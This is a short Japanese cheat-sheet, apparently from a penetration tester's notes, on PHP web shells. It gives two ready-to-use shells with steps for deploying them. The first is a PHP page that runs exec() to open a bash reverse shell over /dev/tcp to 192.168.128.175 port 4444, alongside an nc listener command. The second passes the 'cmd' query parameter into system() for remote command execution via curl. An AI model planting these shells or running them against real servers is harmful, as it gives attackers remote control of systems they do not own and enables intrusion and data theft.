# PHP Webシェル

## リバースシェル
アップロード可能なPHPを設置し、アクセスすると攻撃者へリバースシェルを張るWebシェル。
`/dev/tcp` を使ったbashリバースシェルをPHPの `exec()` から実行する。

使い方:
1. 攻撃者側でリスナーを起動: `nc -lvnp 4444`
2. 対象サーバにこのPHPを設置し、ブラウザ/curlでアクセス
3. IPとポート（`192.168.128.175/4444`）は環境に合わせて書き換える

## Code

```php
<html>
  <body>
    <?php  exec("/bin/bash -c 'bash -i >& /dev/tcp/192.168.128.175/4444 0>&1'"); ?>
  </body>
</html>
```

## cmd実行

使い方:
1. phpが実行できる相手のフォルダに以下のコードを配備。
2. `curl http://$R/d.php?cmd=whoami`

```php
<?php
$cmd = $_GET['cmd'];
$result = system($cmd);

echo "<pre>";
echo $result;
echo "</pre>";

?>
```


## Tag

webshell, php, reverse-shell, pentest, exec, dev-tcp, cmd
